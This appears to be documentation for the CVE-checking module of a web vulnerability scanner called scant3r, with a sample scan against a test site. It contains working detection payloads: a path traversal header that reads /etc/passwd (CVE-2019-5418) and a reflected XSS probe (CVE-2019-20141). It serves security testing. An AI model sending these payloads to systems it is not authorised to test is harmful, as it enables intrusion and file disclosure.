if you need to check for CVE or custom endpoint you can use `cve` module you dont need to write new module for simple thing like this 
cve support `YAMl` template and `Python` scripts


* YAML Template `modules/python/cve/list/templates/`

```yaml
id: NAME OF TEMPLATE8

request:
  method: 
    - GET
    - POST
  paths: # endpoint path
  body: # request body
  headers: # headers
  follow_redirects: false # follow redirects
  match: # match in response
    word: 'match.*.'
    regex: true # use regex or not
```

for example 

```yaml
id: CVE-2019-5418

request:
  method: 
    - GET
  paths:
  body:
  headers:
    - Accept: "../../../../../../../../../../etc/passwd{{"
  follow_redirects: false
  match:
    word: 'root:x:0:0:root'
    regex: false
```

* find phpinfo.php file

```yaml
id: PHP INFO

request:
  method: 
    - GET
  paths:
    - phpinfo.php
    - phpinfo.php3
    - PI.php 
    - PH.php
    - phpINFO.php
    - info.php
    - about.php
  body:
  headers:
  follow_redirects: true
  match:
    word: '(?=.*PHP Version \d.\d.\d)(?=.*Registered PHP Streams )(?=.*PHP License).*'
    regex: true
```


* Python Scripts `modules/python/cve/list/python/`

```python
from core.libs import alert_bug
def main(opts,http):
    request = http.send('GET','http://google.com/')
    alert_bug("EXAMPLE MODULE",request,var="value",new_var="new value")
```
* example : CVE-2019-20141.py
```python
#!/usr/bin/env python3
from urllib.parse import urljoin
from core.libs import alert_bug
from core.libs import Http

MATCH = '><img src=x onerror=alert(1)>>)1(trela=rorreno'

def main(url: str, http: Http) -> dict:
    paths = [
        '/data/autosuggest-remote.php?q="><img%20src=x%20onerror=alert(1)>',
        '/admin/data/autosuggest-remote.php?q="><img%20src=x%20onerror=alert(1)>'
    ]
    
    for path in paths:
        new_url = urljoin(url,path)
        request = http.send('GET', new_url)
        if type(request) != list:
            if request != 0 and MATCH in request.text:
                alert_bug(
                    "CVE-2019-20141",
                    request,
                    match=MATCH
                )
    return {}
```


### Example

```bash
permachine:[knassar702]:~$ echo 'http://testphp.vulnweb.com/secured/' | ./scant3r.py -m cve

   ____              __  ____
  / __/______ ____  / /_|_  /____
 _\ \/ __/ _ `/ _ \/ __//_ </ __/
/___/\__/\_,_/_//_/\__/____/_/

[!] Coded by: Khaled Nassar @knassar702
[!] Version: 0.8#Beta

[INFO][2021-08-06,18:54:57] scant3r -> Load cve Module
[INFO][2021-08-06,18:54:57] scant3r -> Run modules.python.cve
[INFO][2021-08-06,18:54:57] cve -> modules.python.cve.list.python.CVE_2019_20141 Started
[INFO][2021-08-06,18:54:57] cve -> modules.python.cve.list.python.CVE_2014_6271 Started
[INFO][2021-08-06,18:54:57] CVE_2014_6271 -> send the payload with 125 timeout value
[INFO][2021-08-06,18:54:57] cve -> CVE-2012-1823 Started
[INFO][2021-08-06,18:54:57] cve -> CVE-2019-5418 Started
[INFO][2021-08-06,18:54:57] cve -> PHP INFO Started
[INFO][2021-08-06,18:54:57] show_msg -> 
[+] PHP INFO: http://testphp.vulnweb.com/secured/phpinfo.php
  Method: GET
  match: (?=.*PHP Version \d.\d.\d)(?=.*Registered PHP Streams )(?=.*PHP License).*
  regex: True
  found: ['<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "DTD/xhtml1-transitional.dtd">\r\n<html><head>\r\n<style type="text/css">\r\nbody {background-color: #ffffff; color: #000000;}\r\nbody, td, th, h1, h2 {font-family: sans-serif;}\r\npre {margin: 0px; font-family: monospace;}\r\na:link {color: #000099; text-decoration: none; background-color: #ffffff;}\r\na:hover {text-decoration: underline;}\r\ntable {border-collapse: collapse;}\r\n.center {text-align: center;}\r\n.center table { margin-left: auto; margin-right: auto; text-align: left;}\r\n.center th { text-align: center !important; }\r\ntd, th { border: 1px solid #000000; font-size: 75%; vertical-align: baseline;}\r\nh1 {font-size: 150%;}\r\nh2 {font-size:    <<<<< ETC >>>>>']
        ---- Request ----
        
GET http://testphp.vulnweb.com/secured/phpinfo.php HTTP/1.1
User-agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:86.0) Gecko/20100101 Firefox/86.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Content-Type: text/html

        
        --------

```
